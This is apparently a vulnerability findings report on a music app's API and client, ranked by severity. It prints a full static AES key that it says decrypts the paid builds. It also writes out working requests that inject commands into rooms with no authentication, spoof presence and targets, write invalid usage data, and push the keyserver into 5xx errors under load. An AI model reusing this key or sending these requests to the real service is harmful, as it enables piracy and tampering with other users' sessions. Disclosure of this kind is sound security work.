# findings

every row is something i actually reproduced by hand, not theory.

## critical

### 1. static aes key in the client

key `47cdaed9f48d3a3869b11d6e5578bfbb889f3ad5850e6bc509da04453a982c70`
is baked into every client, not derived from the access key, never changes.

```
any build -> key -> decrypt every build
the key cannot be rotated without breaking installed clients
```

proof: `tools/decrypt.js` decrypted the apk, the exe and the appimage in full.

## high

### 2. install path with no rate limit and no real auth

```
GET /v1/update/{platform}/file   X-Access-Key
```

4000 back to back requests, zero 429, zero 1015. the only auth is the key, and
the key is reusable. so redistributing builds costs them someone elses money and
quota.

### 3. key not bound to a device

one key installs on any number of devices any number of times. there is an
account binding, but it does not limit download or install.

## medium

### 4. `/v1/users/{id}` returns email

```
GET /v1/users/usr_xxx  ->  {..., "email":"..."}
```

ids are random so this is not a mass dump, but any known id is an email.

### 5. sync for rooms with no auth

```
GET  /v1/sync?group=room:ZZ9Y8X              200 with zero auth headers
POST /v1/sync/command                        200 with zero auth
POST /v1/sync/leave                          200 with zero auth
```

a command is written and then read back. proof:

```
POST /v1/sync/command
{"group":"room:ZZ9Y8X","target":"all","command":{"type":"play","trackId":"yt:injected"}}
-> {"ok":true}

GET /v1/sync?group=room:ZZ9Y8X
-> {"commands":[{"from":"dev_attacker01",
    "command":{"type":"play","trackId":"yt:injected"},"at":1796402692406}]}
```

limit: room codes are `getRandomValues(6)` over a 32 char alphabet, about 1.07
billion. 3000 random codes gave zero live rooms. so its a targeted intercept if
the code leaks, not a mass takeover.

### 6. commands accept any target

```
{"group":"room:X","target":"dev_foreign","command":{...}}  -> ok
{"target":"all"}                                          -> ok
{"target":"*"}                                            -> ok
```

room membership is not checked at all. any valid jwt can write to any room for
any target.

## low

### 7. presence spoof

```
POST /v1/presence/heartbeat {"userId":"usr_other","username":"victim"}
-> 204
```

you can hold someone elses status online.

### 8. usage writes with no validation

```
POST /v1/usage {"listenMs": 999999999999, "plays": 1000000}  -> 200 ok
POST /v1/usage {"listenMs": -1, "plays": -5}                 -> 200 ok
POST /v1/usage {"listenMs": "x"}                             -> 200 ok
```

whatever this feeds, it is fed garbage.

### 9. keyserver throws 5xx under load

```
4000 requests on /v1/account/link at 64 concurrency
200 804, 409 56, 500 3140
parallel real /v1/check: 19 ok, 6 got 500
after the load all 200
```

transient, self heals, the waf steps in above this volume. not a kill.

### 10. small stuff

```
POST /v1/keys with body null -> 500 {"code":"server"}  unhandled exception
/v1/account/link leaks keyId, keyHint, label and the discord handle
/v1/check returns a messages array, a push channel into the client
```

## the attack surface they left open

it is easy to list what held and call it a score. it is not. every "held" below is
a framework default or a config line, and each one sits next to a hole they chose:

```
protected                          what it hides
sqli in x-access-key / trackId       parameterized   an api key path with no rate limit
nosqli                               parameterized   a user id that returns email
path traversal in platform           whitelist       a keyserver that 5xx's under load
jwt alg none / role in payload       401             no device binding on the key
hs256 vs 10k wordlist                not cracked     a static aes key in the apk
mass assignment keyRole isAdmin      ignored         rooms with no auth at all
prototype pollution __proto__        no effect       debug env hooks in the release
x-user-id spoofing                   401             presence you can spoof anyway
login limiter via xff                ignored         install path with no real auth
cf-connecting-ip spoofing            403             cloudflare is the whole perimeter
storage bomb via playback            sanitized       commands that accept any target
storage bomb via sync                413             sync for rooms with no auth
```

These protections come from rust and a jwt crate. The components the vendor wrote
— the key model, the room sync, the install path — are the ones with issues.

## score

```
critical  1
high      2
medium    2
low       5
```

Only the critical (static AES key) removes the paid gate. The remaining items are
narrow or targeted.
